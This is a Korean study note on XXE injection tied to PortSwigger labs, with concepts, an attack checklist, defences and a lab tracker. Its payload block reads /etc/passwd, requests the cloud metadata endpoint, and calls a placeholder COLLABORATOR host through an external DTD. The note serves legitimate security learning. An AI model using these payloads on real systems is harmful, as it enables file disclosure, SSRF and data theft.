# XML 외부 엔티티 (XXE) 인젝션

- 원문 주제: XML external entity (XXE) injection
- 공식 랩 목록: [LABS.md](../../LABS.md#xxe)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

XML 파서가 **외부 엔티티**를 처리하도록 설정돼 있을 때, 공격자가 정의한 엔티티로 서버 파일을 읽거나 SSRF, 데이터 유출을 일으키는 취약점.

- 일반 외부 엔티티: `<!ENTITY xxe SYSTEM "file:///etc/passwd">` → 본문에서 `&xxe;`로 참조
- 파라미터 엔티티: `%name;` 형태. 응답에 값이 안 보일 때(blind) 외부 DTD와 함께 OOB/에러 채널로 유출
- XInclude: XML 문서 전체를 제어 못 하고 일부 값만 주입할 때 사용

## 공격 흐름 / 체크리스트

1. XML을 받는 엔드포인트를 찾는다(Content-Type: application/xml, SOAP 등).
2. DOCTYPE과 엔티티를 주입해 `&xxe;`가 응답에 반영되는지 본다(in-band).
3. 반영 안 되면(blind) 파라미터 엔티티 + 외부 DTD로 OOB(Collaborator)나 에러 메시지 채널을 쓴다.
4. XML 전체를 제어 못 하면 XInclude를 시도한다.
5. 파일 업로드가 XML 기반(SVG, DOCX 등)이면 그쪽으로도 시도한다.

## 자주 쓰는 페이로드

```text
# 파일 읽기 (in-band)
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>

# SSRF
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">

# Blind OOB (외부 DTD 호출)
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://COLLABORATOR/x"> %xxe; ]>

# XInclude (값 일부만 제어할 때)
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/></foo>
```

## 방어 방법

- XML 파서에서 **DTD와 외부 엔티티 처리를 비활성화**한다(가장 확실).
- 라이브러리별 안전한 설정을 쓴다(예: Java `setFeature("disallow-doctype-decl", true)`).
- 가능하면 XML 대신 JSON 등 단순한 포맷을 쓴다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [외부 엔티티로 파일을 읽어오는 XXE](https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files) |[풀이](01-exploiting-xxe-to-retrieve-files.md) |
| ⬜ | 🟢 초급 | [XXE로 SSRF 공격하기](https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf) |[풀이](02-exploiting-xxe-to-perform-ssrf.md) |
| ⬜ | 🟡 중급 | [OOB 상호작용을 이용한 Blind XXE](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction) |[풀이](03-xxe-with-out-of-band-interaction.md) |
| ⬜ | 🟡 중급 | [XML 파라미터 엔티티와 OOB 상호작용을 이용한 Blind XXE](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities) |[풀이](04-xxe-with-out-of-band-interaction-using-parameter-entities.md) |
| ⬜ | 🟡 중급 | [악성 외부 DTD로 데이터를 유출하는 Blind XXE](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration) |[풀이](05-xxe-with-out-of-band-exfiltration.md) |
| ⬜ | 🟡 중급 | [에러 메시지로 데이터를 가져오는 Blind XXE](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-data-retrieval-via-error-messages) |[풀이](06-xxe-with-data-retrieval-via-error-messages.md) |
| ⬜ | 🟡 중급 | [XInclude로 파일 읽어오기](https://portswigger.net/web-security/xxe/lab-xinclude-attack) |[풀이](07-xinclude-attack.md) |
| ⬜ | 🟡 중급 | [이미지 파일 업로드를 통한 XXE](https://portswigger.net/web-security/xxe/lab-xxe-via-file-upload) |[풀이](08-xxe-via-file-upload.md) |
| ⬜ | 🔴 고급 | [로컬 DTD를 재활용해 데이터를 가져오는 XXE](https://portswigger.net/web-security/xxe/blind/lab-xxe-trigger-error-message-by-repurposing-local-dtd) |[풀이](09-xxe-trigger-error-message-by-repurposing-local-dtd.md) |

## 참고

- [PortSwigger — XXE injection](https://portswigger.net/web-security/xxe)
- [OWASP — XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
